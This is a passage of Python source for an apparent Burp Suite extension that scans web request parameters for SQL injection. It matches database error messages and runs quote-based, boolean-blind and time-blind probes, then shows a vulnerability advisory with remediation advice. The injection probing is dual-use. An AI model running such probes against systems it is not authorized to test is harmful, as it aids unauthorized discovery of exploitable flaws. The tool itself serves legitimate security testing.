Error","Warning.*?\\Wibase_","org\\.firebirdsql\\.jdbc","Pdo[./_\\\\]Firebird","SQLite/JDBCDriver","SQLite\\.Exception","(Microsoft|System)\\.Data\\.SQLite\\.SQLiteException","Warning.*?\\W(sqlite_|SQLite3::)","\\[SQLITE_ERROR\\]","SQLite error \\d+:","sqlite3.OperationalError:","SQLite3::SQLException","org\\.sqlite\\.JDBC","Pdo[./_\\\\]Sqlite","SQLiteException","SQL error.*?POS([0-9]+)","Warning.*?\\Wmaxdb_","DriverSapDB","-3014.*?Invalid end of SQL statement","com\\.sap\\.dbtech\\.jdbc","\\[-3008\\].*?: Invalid keyword or missing delimiter","Warning.*?\\Wsybase_","Sybase message","Sybase.*?Server message","SybSQLException","Sybase\\.Data\\.AseClient","com\\.sybase\\.jdbc","Warning.*?\\Wingres_","Ingres SQLSTATE","Ingres\\W.*?Driver","com\\.ingres\\.gcf\\.jdbc","Exception (condition )?\\d+\\. Transaction rollback","com\\.frontbase\\.jdbc","Syntax error 1. Missing","(Semantic|Syntax) error [1-4]\\d{2}\\.","Unexpected end of command in statement \\[","Unexpected token.*?in statement \\[","org\\.hsqldb\\.jdbc","org\\.h2\\.jdbc","\\[42000-192\\]","![0-9]{5}![^\\n]+(failed|unexpected|error|syntax|expected|violation|exception)","\\[MonetDB\\]\\[ODBC Driver","nl\\.cwi\\.monetdb\\.jdbc","Syntax error: Encountered","org\\.apache\\.derby","ERROR 42X01",", Sqlstate: (3F|42).{3}, (Routine|Hint|Position):","/vertica/Parser/scan","com\\.vertica\\.jdbc","org\\.jkiss\\.dbeaver\\.ext\\.vertica","com\\.vertica\\.dsi\\.dataengine","com\\.mckoi\\.JDBCDriver","com\\.mckoi\\.database\\.jdbc","&lt;REGEX_LITERAL&gt;","com\\.facebook\\.presto\\.jdbc","io\\.prestosql\\.jdbc","com\\.simba\\.presto\\.jdbc","UNION query has different number of fields: \\d+, \\d+","Altibase\\.jdbc\\.driver","com\\.mimer\\.jdbc","Syntax error,[^\\n]+assumed to mean","io\\.crate\\.client\\.jdbc","encountered after end of query","A comparison operator is required here","-10048: Syntax error","rdmStmtPrepare\\(.+?\\) returned","SQ074: Line \\d+:","SR185: Undefined procedure","SQ200: No table ","Virtuoso S0002 Error","\\[(Virtuoso Driver|Virtuoso iODBC Driver)\\]\\[Virtuoso Server\\]"]
				normalDetection=['"',';','\'']
				vulnDescription=""
				searchFound=None
				for kk in normalDetection:
					value=str(param_value)+kk
					if ptype == 0 or ptype == 1:
						new_paramters_value = self._helpers.buildParameter(name, value, ptype)
						updated_request = self._helpers.updateParameter(request, new_paramters_value)
					else:
						oldjsonreq=json.loads(requestBody)
						newjsonreq=self.replaceInJSONRequestBody(oldjsonreq,name,param_value,value)
						updated_request = self._helpers.buildHttpMessage(headers, json.dumps(newjsonreq))
					attack = self.makeRequest(Comp_req, updated_request)
					response1 = attack.getResponse()
					responseString=response1[self._helpers.analyzeResponse(response1).getBodyOffset():].tostring()
					for j in self.error_array:
						x=re.search(j,responseString)
						if(x):
							vulnDescription="The following SQL error message regex - '"+j+"' has been matched in the response.\n"
							sqli_description.append(vulnDescription)
							searchFound=True
							score=score+3
							tempAttack=attack
							break
					new_time = datetime.datetime.today()
				# response_str1 = self._helpers.bytesToString(response1)
				if(searchFound == None):
					singleQuoteStatusOutput=[]
					singleQuoteResponseLengthOutput=[]
					for jj in singleQuoteValue:
						value=str(param_value)+jj
						if ptype == 0 or ptype == 1:
							new_paramters_value = self._helpers.buildParameter(name, value, ptype)
							updated_request = self._helpers.updateParameter(request, new_paramters_value)
						else:
							oldjsonreq=json.loads(requestBody)
							newjsonreq=self.replaceInJSONRequestBody(oldjsonreq,name,param_value,value)
							updated_request = self._helpers.buildHttpMessage(headers, json.dumps(newjsonreq))
						attack = self.makeRequest(Comp_req, updated_request)
						response1 = attack.getResponse()
						responseLength=len(response1[self._helpers.analyzeResponse(response1).getBodyOffset():].tostring())
						singleQuoteResponseLengthOutput.append(responseLength)
						new_time = datetime.datetime.today()
				# response_str1 = self._helpers.bytesToString(response1)
						singleQuoteStatusOutput.append(attack.getStatusCode())
					tempAttack=attack
				sqlireqresp.append(tempAttack)
				searchFound2=None
				if(searchFound == None):
					if((singleQuoteStatusOutput[0]==singleQuoteStatusOutput[2])  and (singleQuoteStatusOutput[1]!=singleQuoteStatusOutput[0])):
						score=score+2
						searchFound2=True
						sqli_description.append("The application is responding with "+str(singleQuoteStatusOutput[0])+" status code if odd number of quotes are supplied and responding with "+str(singleQuoteStatusOutput[1])+" status code if even number of quotes are supplied in the "+ self._helpers.urlDecode(name) +" parameter. Please confirm the SQL injection using the SQLMap or Ghauri tool")
					else:
						if((singleQuoteResponseLengthOutput[0]==singleQuoteResponseLengthOutput[2]) and (singleQuoteResponseLengthOutput[1]==singleQuoteResponseLengthOutput[3]) and (singleQuoteResponseLengthOutput[1]!=singleQuoteResponseLengthOutput[0])):
							score=score+1
							sqli_description.append("The application is responding with "+str(singleQuoteResponseLengthOutput[0])+" length if odd number of quotes are supplied and responding with "+str(singleQuoteResponseLengthOutput[1])+" length if even number of quotes are supplied in the "+ self._helpers.urlDecode(name) +" parameter. Please confirm the SQL injection using the SQLMap or Ghauri tool.")
						else:
							sqli_description.append("")
				# print(score)

				# ============================================================
				# Stage 3a – Boolean-Based Blind SQLi (automatic, no toggle)
				# Runs only when both error-based and behavioral checks miss.
				# Requires 2 confirmed TRUE/FALSE payload pairs (eliminates
				# false positives from dynamic pages).  Updates sqli_description
				# in-place so the per-parameter index alignment stays intact.
				# ============================================================
				searchFound3 = None
				searchFound4 = None
				if searchFound == None and searchFound2 == None:
					param_ctx  = self.detectParamContext(param_value)
					bool_pairs = self.getBooleanPayloadPairs(param_ctx)
					# Fresh baseline request for this parameter
					bl_atk  = self.makeRequest(Comp_req, request)
					bl_resp = bl_atk.getResponse()
					bl_len  = len(bl_resp[self._helpers.analyzeResponse(bl_resp).getBodyOffset():].tostring())
					bl_st   = self._helpers.analyzeResponse(bl_resp).getStatusCode()
					bool_confirmed = 0
					bool_last_atk  = None
					b_t_len = b_f_len = b_t_st = b_f_st = 0
					for (true_pl, false_pl) in bool_pairs:
						t_val = str(param_value) + true_pl
						f_val = str(param_value) + false_pl
						if ptype == 0 or ptype == 1:
							t_req = self._helpers.updateParameter(request, self._helpers.buildParameter(name, self._helpers.urlEncode(t_val), ptype))
							f_req = self._helpers.updateParameter(request, self._helpers.buildParameter(name, self._helpers.urlEncode(f_val), ptype))
						else:
							t_req = self._helpers.buildHttpMessage(headers, json.dumps(self.replaceInJSONRequestBody(json.loads(requestBody), name, param_value, t_val)))
							f_req = self._helpers.buildHttpMessage(headers, json.dumps(self.replaceInJSONRequestBody(json.loads(requestBody), name, param_value, f_val)))
						t_atk  = self.makeRequest(Comp_req, t_req)
						t_resp = t_atk.getResponse()
						t_len  = len(t_resp[self._helpers.analyzeResponse(t_resp).getBodyOffset():].tostring())
						t_st   = self._helpers.analyzeResponse(t_resp).getStatusCode()
						f_atk  = self.makeRequest(Comp_req, f_req)
						f_resp = f_atk.getResponse()
						f_len  = len(f_resp[self._helpers.analyzeResponse(f_resp).getBodyOffset():].tostring())
						f_st   = self._helpers.analyzeResponse(f_resp).getStatusCode()
						TOL = 50  # bytes tolerance for "same response"
						true_ok    = (abs(t_len - bl_len) <= TOL and t_st == bl_st)
						false_diff = (abs(f_len - bl_len) > TOL  or  f_st != bl_st)
						t_f_diff   = (abs(t_len - f_len)  > TOL  or  t_st != f_st)
						if true_ok and false_diff and t_f_diff:
							bool_confirmed += 1
							bool_last_atk   = t_atk
							b_t_len = t_len; b_f_len = f_len
							b_t_st  = t_st;  b_f_st  = f_st
							if bool_confirmed >= 2:
								break
					if bool_confirmed >= 2:
						score = score + 2
						b_desc = ("[Boolean-Based Blind] Confirmed with 2 independent payload pairs. "
						          "Parameter: <b>" + self._helpers.urlDecode(name) + "</b>. "
						          "Context: " + param_ctx + ". "
						          "TRUE: " + str(b_t_len) + " bytes/status " + str(b_t_st) + ", "
						          "FALSE: " + str(b_f_len) + " bytes/status " + str(b_f_st) + ". "
						          "Please confirm with SQLMap or Ghauri.")
						# Update last entry in-place (Stage 2 appended "" for this param)
						if sqli_description and sqli_description[-1] == "":
							sqli_description[-1] = b_desc
						else:
							sqli_description.append(b_desc)
						sqlireqresp[-1] = bool_last_atk
						searchFound3 = True
					elif bool_confirmed == 1:
						score = score + 1
						b_desc = ("[Boolean-Based Blind – Tentative] Single-pair differential. "
						          "Parameter: <b>" + self._helpers.urlDecode(name) + "</b>. "
						          "TRUE: " + str(b_t_len) + " bytes/status " + str(b_t_st) + ", "
						          "FALSE: " + str(b_f_len) + " bytes/status " + str(b_f_st) + ". "
						          "Please confirm with SQLMap or Ghauri.")
						if sqli_description and sqli_description[-1] == "":
							sqli_description[-1] = b_desc
						else:
							sqli_description.append(b_desc)
						sqlireqresp[-1] = bool_last_atk
						searchFound3 = True

				# ============================================================
				# Stage 3b – Time-Based Blind SQLi with Baseline Correction
				# Measures 3 baseline requests, then requires delay > baseline
				# + 4.5 s on TWO independent requests of the same payload.
				# Eliminates slow-server and transient-jitter false positives.
				# ============================================================
				if searchFound == None and searchFound2 == None and searchFound3 == None:
					param_ctx_tb = self.detectParamContext(param_value)
					bl_times = []
					for _bl in range(3):
						_bt0 = time.time()
						self.makeRequest(Comp_req, request)
						bl_times.append(time.time() - _bt0)
					baseline_rtt = sum(bl_times) / len(bl_times)
					threshold    = baseline_rtt + 4.5
					for tp in self.getTimeBasedPayloads(param_ctx_tb):
						tp_val = str(param_value) + tp
						if ptype == 0 or ptype == 1:
							tp_req = self._helpers.updateParameter(request, self._helpers.buildParameter(name, self._helpers.urlEncode(tp_val), ptype))
						else:
							tp_req = self._helpers.buildHttpMessage(headers, json.dumps(self.replaceInJSONRequestBody(json.loads(requestBody), name, param_value, tp_val)))
						tp_t0   = time.time()
						tp_atk  = self.makeRequest(Comp_req, tp_req)
						tp_diff = time.time() - tp_t0
						if tp_diff >= threshold:
							# Second confirmation request
							tp2_t0   = time.time()
							tp2_atk  = self.makeRequest(Comp_req, tp_req)
							tp2_diff = time.time() - tp2_t0
							if tp2_diff >= threshold:
								score = score + 2
								t_desc = ("[Time-Based Blind] Delay ~" + str(round(tp_diff, 2)) +
								          "s (baseline " + str(round(baseline_rtt, 2)) +
								          "s, threshold " + str(round(threshold, 2)) + "s). "
								          "Parameter: <b>" + self._helpers.urlDecode(name) + "</b>. "
								          "Payload: " + tp +
								          ". Confirmed on 2 independent requests. Confirm with SQLMap or Ghauri.")
								if sqli_description and sqli_description[-1] == "":
									sqli_description[-1] = t_desc
								else:
									sqli_description.append(t_desc)
								sqlireqresp[-1] = tp_atk
								searchFound4 = True
								break

				# print(score)
				# Manual blind: only fires when ALL auto-stages found nothing AND toggle is ON
				if(searchFound == None and searchFound2==None and searchFound3==None and searchFound4==None and self.blindSQLi.isSelected()):
					for bb in self.finalPayloads:
						value=str(param_value)+bb
						if ptype == 0 or ptype == 1:
							new_paramters_value = self._helpers.buildParameter(name, self._helpers.urlEncode(value), ptype)
							updated_request = self._helpers.updateParameter(request, new_paramters_value)
						else:
							oldjsonreq=json.loads(requestBody)
							newjsonreq=self.replaceInJSONRequestBody(oldjsonreq,name,param_value,value)
							updated_request = self._helpers.buildHttpMessage(headers, json.dumps(newjsonreq))
						start_time=time.time()
						attack = self.makeRequest(Comp_req, updated_request)
						end_time=time.time()
						timeDiff=end_time-start_time
						# print(timeDiff)
						if((int(timeDiff)%5)==0 and int(timeDiff)!=0):
							score=score+2
							sqli_description.append("The application is responding with a delay of "+str(timeDiff)+" length if the following timebased payload "+str(bb)+" is supplied in the "+ self._helpers.urlDecode(name) +" parameter. Please confirm the SQL injection using the SQLMap or Ghauri tool.")
						else:
							sqli_description.append("")
				# print(score)
				if score >= 1: SQLiimp = self.CHECK
				if score >= 2: SQLiimp = self.FOUND
				sqliflag = self.checkBetterScore(score,sqliflag)
				resultsqli.append(SQLiimp)
				time.sleep(delay)
			
		# ----------------------------------------------------------------
		# Path Parameter Detection
		# Run after the regular param loop so that numeric/UUID segments
		# in the URL path are also tested.  Results are appended to the
		# same lists so the existing UI (tree, advisory, req/resp viewers)
		# displays them identically to normal parameter findings.
		# ----------------------------------------------------------------
		sqliflag = self.testPathParams(
			Comp_req, request, requestURL, requestBody, headers,
			param_new, resultsqli, sqlireqresp, sqli_description,
			excludedParameters, delay, sqliflag
		)

		if SQLiimp != "Disabled":
			if sqliflag >= 2: SQLiimp = self.FOUND
			elif sqliflag == 1: SQLiimp = self.CHECK
			else: SQLiimp = self.NOT_FOUND
		try:

			self.addToLog(messageInfo,  SQLiimp,  param_new, resultsqli,  sqlireqresp, sqli_description,  req_time.strftime('%H:%M:%S %m/%d/%y'))
		except Exception as e:
			print(e)
		return
	
	def checkBetterScore(self, score, ogscore):
		if score > ogscore:
			ogscore = score
		return ogscore


	def makeRequest(self, messageInfo, message):
		request = messageInfo.getRequest()
		requestURL = self._helpers.analyzeRequest(messageInfo).getUrl()
		return self._callbacks.makeHttpRequest(self._helpers.buildHttpService(str(requestURL.getHost()), int(requestURL.getPort()), requestURL.getProtocol() == "https"), message)

	
	def addToLog(self, messageInfo,  SQLiimp,  parameters,  resultsqli,  sqlireqresp,  sqli_description,  req_time):
		requestInfo = self._helpers.analyzeRequest(messageInfo)
		method = requestInfo.getMethod()
		self._lock.acquire()
		row = self._log.size()
		self._log.add(LogEntry(self._callbacks.saveBuffersToTempFiles(messageInfo), requestInfo.getUrl(),method,SQLiimp, req_time, parameters,resultsqli, sqlireqresp,  sqli_description)) # same requests not include again.
		SwingUtilities.invokeLater(UpdateTableEDT(self,"insert",row,row))
		self._lock.release()
		
class Table(JTable):

	def __init__(self, extender):
		self._extender = extender
		self.setModel(extender)
		self.addMouseListener(mouseclick(self._extender))
		self.getColumnModel().getColumn(0).setPreferredWidth(0)
		self.setRowSelectionAllowed(True)
		self.setFillsViewportHeight(True)   # no blank gap below last row
		self.setDoubleBuffered(True)         # smooth repaints under heavy load
		LogEntry = []
		return

	#Set color for cells in tables
	def prepareRenderer(self, renderer, row, col):
		comp = JTable.prepareRenderer(self, renderer, row, col)
		modelRow = self.convertRowIndexToModel(row)
		value = self._extender.getValueAt(modelRow, col)
		# Cache selectedRow once (calling getSelectedRow per-cell caused scroll lag)
		selectedRow = self.getSelectedRow()

		if selectedRow == row:
			comp.setBackground(Color.WHITE)
			comp.setForeground(Color.BLACK)
		elif col == 4:
			if value == self._extender.FOUND:
				comp.setBackground(Color(179, 0, 0))
				comp.setForeground(Color.WHITE)
			elif value == self._extender.CHECK:
				comp.setBackground(Color(255, 153, 51))
				comp.setForeground(Color.BLACK)
			elif value == self._extender.NOT_FOUND:
				comp.setBackground(Color.LIGHT_GRAY)
				comp.setForeground(Color.BLACK)
			elif value == "Disabled":
				comp.setBackground(Color.LIGHT_GRAY)
				comp.setForeground(Color.BLACK)
		else:
			comp.setForeground(Color.BLACK)
			comp.setBackground(Color.LIGHT_GRAY)

		return comp


	#open Issue tab to display vulnerable parameters
	def changeSelection(self, row, col, toggle, extend):
		
		if col >= 0:
			self.performAction(row)
			self._extender.issuetab.setSelectedIndex(1)
			self._extender.tree.expandRow(0)

			# Always populate Request/Response viewers regardless of SQLi status
			# so that "Not Found" rows also show their request/response content.
			try:
				logEntry = self._extender._log.get(self._extender.logTable.convertRowIndexToModel(row))
				self._extender._currentlyDisplayedItem = logEntry._requestResponse
				self._extender._requestViewer.setMessage(logEntry._requestResponse.getRequest(), True)
				resp = logEntry._requestResponse.getResponse()
				if resp is not None:
					self._extender._responseViewer.setMessage(resp, False)
				else:
					self._extender._responseViewer.setMessage(None, False)
			except Exception as e:
				pass

		if col == 4:
			self._extender.tree.collapseRow(2)
			self._extender.tree.collapseRow(3)
			self._extender.tree.expandRow(1)
	
		if col == 5:
			self._extender.tree.collapseRow(1)
			self._extender.tree.collapseRow(3)
			self._extender.tree.expandRow(2)

		if col == 6:
			self._extender.tree.collapseRow(1)
			self._extender.tree.collapseRow(2)
			self._extender.tree.expandRow(3)

		JTable.changeSelection(self, row, col, toggle, extend)
		return

	#Add parameters to array for every issue found for a particular request
	def performAction(self, row):
		model = self._extender.tree.getModel()
		root = model.getRoot()
		root.removeAllChildren()
		model.reload()
	
		self.sqliroot = DefaultMutableTreeNode('SQL Injection')
		root.add(self.sqliroot)

		
		resultsqli = []
		
		logEntry = self._extender._log.get(self._extender.logTable.convertRowIndexToModel(row))
		
		resultsqli = logEntry._resultsqli
		parameter = logEntry._parameter
		
		for i in range(len(parameter)):
			try:
			
				if resultsqli[i] == self._extender.CHECK or resultsqli[i] == self._extender.FOUND:
					array = []
					array.append(parameter[i].getName())
					self._extender.addIssues(self.sqliroot, array)
			except Exception as e:
				pass

		self._extender.rowSelected = row

		return

#
# Synthetic parameter object for URL path segments (numeric IDs and UUIDs).
# Implements the same interface as Burp's IParameter so the existing tree,
# advisory panel, and request/response viewers work without any changes.
#
class PathParam:
	def __init__(self, name, value, segment_idx):
		self._name        = name
		self._value       = value
		self._segment_idx = segment_idx
	def getName(self):
		return self._name
	def getValue(self):
		return self._value
	def getType(self):
		return 99  # sentinel – never a real Burp parameter type

#
#Log to Store Data of Requests
#
class LogEntry:

	def __init__(self, requestResponse, url, method, SQLiimp, req_time, parameter,  resultsqli, sqlireqresp,  sqli_description):
		
		self._requestResponse = requestResponse
		self._url = url
		self._method = method
		
		self._SQLiStatus = SQLiimp
		
		self._req_time = req_time
		self._parameter = parameter
		
		self._resultsqli = resultsqli
		
		self._sqlireqresp = sqlireqresp
		self._sqli_description = sqli_description
		
		return

#
#Mouse Adapter to click on Table and Tree to display data
#
class mouseclick(MouseAdapter):

	def __init__(self, extender):
		self._extender = extender

	def mouseReleased(self, evt):
		if evt.button == 3:
			self._extender.menu.show(evt.getComponent(), evt.getX(), evt.getY())
		self.path = self._extender.tree.getLastSelectedPathComponent()
		if self.path != None:
			row = self._extender.rowSelected
			logEntry = self._extender._log.get(self._extender.logTable.convertRowIndexToModel(row))
			parameter = logEntry._parameter
			sqlireqresp = logEntry._sqlireqresp
			sqli_description = logEntry._sqli_description
			url = logEntry._url.toString()
			for i in range(len(parameter)):
				
					if str(self.path.getParent()) == "SQL Injection":
						if str(self.path) == parameter[i].getName():
							self._extender.textfield.setText("")
							confidence = self.checkConfidence(logEntry._resultsqli[i])
						self._extender.kit.insertHTML(self._extender.doc, self._extender.doc.getLength(), "<h1>"+str(self.path.getParent())+"</h1>", 0, 0, None)
						self._extender.kit.insertHTML(self._extender.doc, self._extender.doc.getLength(), "<br><table cellspacing=\"1\" cellpadding=\"0\"><tr><td>Issue:</td> <td><b>"+str(self.path.getParent())+"<b></td></tr><tr><td>Severity:</td> <td><b>High<b></td></tr><tr><td>Confidence:</td> <td>"+confidence+"</td></tr><tr><td>URL:</td> <td><b>"+url+"</b><td></tr></table>", 0, 0, None)
						self._extender.kit.insertHTML(self._extender.doc, self._extender.doc.getLength(), "<br style=\"margin:0px\"><h3>Description</h3>", 0, 0, None)
						self._extender.kit.insertHTML(self._extender.doc, self._extender.doc.getLength(), "The Parameter <b>" + self._extender._helpers.urlDecode(str(self.path)) + "</b> is Vulnerable to <b>" + str(self.path.getParent()) + "</b>", 0, 0, None)
						self._extender.kit.insertHTML(self._extender.doc, self._extender.doc.getLength(), sqli_description[i], 0, 0, None)
						self._extender.kit.insertHTML(self._extender.doc, self._extender.doc.getLength(), "SQL injection vulnerabilities arise when user-controllable data is incorporated into database SQL queries in an unsafe manner. An attacker can supply crafted input to break out of the data context in which their input appears and interfere with the structure of the surrounding query.<br>A wide range of damaging attacks can often be delivered via SQL injection, including reading or modifying critical application data, interfering with application logic, escalating privileges within the database and taking control of the database server.", 0, 0, None)
						self._extender.kit.insertHTML(self._extender.doc, self._extender.doc.getLength(), "<br><h3>Remediation</h3>", 0, 0, None)
						self._extender.kit.insertHTML(self._extender.doc, self._extender.doc.getLength(), "The most effective way to prevent SQL injection attacks is to use parameterized queries (also known as prepared statements) for all database access. This method uses two steps to incorporate potentially tainted data into SQL queries: first, the application specifies the structure of the query, leaving placeholders for each item of user input; second, the application specifies the contents of each placeholder. Because the structure of the query has already been defined in the first step, it is not possible for malformed data in the second step to interfere with the query structure. You should review the documentation for your database and application platform to determine the appropriate APIs which you can use to perform parameterized queries. It is strongly recommended that you parameterize every variable data item that is incorporated into database queries, even if it is not obviously tainted, to prevent oversights occurring and avoid vulnerabilities being introduced by changes elsewhere within the code base of the application.<br>You should be aware that some commonly employed and recommended mitigations for SQL injection vulnerabilities are not always effective:<br><br>1. One common defense is to double up any single quotation marks appearing within user input before incorporating that input into a SQL query. This defense is designed to prevent malformed data from terminating the string into which it is inserted. However, if the data being incorporated into queries is numeric, then the defense may fail, because numeric data may not be encapsulated within quotes, in which case only a space is required to break out of the data context and interfere with the query. Further, in second-order SQL injection attacks, data that has been safely escaped when initially inserted into the database is subsequently read from the database and then passed back to it again. Quotation marks that have been doubled up initially will return to their original form when the data is reused, allowing the defense to be bypassed.<br>2. Another often cited defense is to use stored procedures for database access. While stored procedures can provide security benefits, they are not guaranteed to prevent SQL injection attacks. The same kinds of vulnerabilities that arise within standard dynamic SQL queries can arise if any SQL is dynamically constructed within stored procedures. Further, even if the procedure is sound, SQL injection can arise if the procedure is invoked in an unsafe manner using user-controllable data.", 0, 0, None)
						self._extender.textfield.setCaretPosition(0)
						self._extender.selectedreq = sqlireqresp[i]
						response = sqlireqresp[i].getResponse()
						self._extender._requestViewer.setMessage(sqlireqresp[i].getRequest(), True)
						self._extender._responseViewer.setMessage(sqlireqresp[i].getResponse(), False)
						self._extender._currentlyDisplayedItem = sqlireqresp[i]
						self._extender._texteditor.setText(response)
						response_str = self._extender._helpers.bytesToString(response)
						for error in self._extender.error_array:
							if error in response_str:
								self._extender._texteditor.setSearchExpression(error)
								break
							else:
								pass

	#Color of Confidence in Description
	def checkConfidence(self, value):
		if value == self._extender.FOUND:
			return '<b style="color:red;">Firm</b>'
		elif value == self._extender.CHECK:
			return '<b style="color:orange;">Tentative</b>'

#
#Autoscroll enabling feature
#
class autoScrollListener(AdjustmentListener):
	def __init__(self, extender):
		self._extender = extender

	def adjustmentValueChanged(self, e):
		# Skip the snap while the user is actively dragging (getValueIsAdjusting
		# returns True during drag).  Without this guard the listener immediately
		# overrides any manual scroll-up the user makes.
		if self._extender.autoScroll.isSelected() is True:
			if not e.getValueIsAdjusting():
				e.getAdjustable().setValue(e.getAdjustable().getMaximum())

#
#Menu Iten Added on Right Click which sends request to Trishul
#
class handleMenuItems(ActionListener):
	def __init__(self, extender, messageInfo, menuName):
		self._extender = extender
		self._menuName = menuName
		self._messageInfo = messageInfo

	def actionPerformed(self, e):
		start_new_thread(self._extender.sendRequestToSQLiDetector,(self._messageInfo,))

#
#Function to insert request details into the table
#
class UpdateTableEDT(Runnable):
	def __init__(self,extender,action,firstRow,lastRow):
		self._extender=extender
		self._action=action
		self._firstRow=firstRow
		self._lastRow=lastRow

	def run(self):
		if self._action == "insert":
			self._extender.fireTableRowsInserted(self._firstRow, self._lastRow)
		elif self._action == "update":
			self._extender.fireTableRowsUpdated(self._firstRow, self._lastRow)
		elif self._action == "delete":
			self._extender.fireTableRowsDeleted(self._firstRow, self._lastRow)
		else:
			print("Invalid action in UpdateTableEDT")
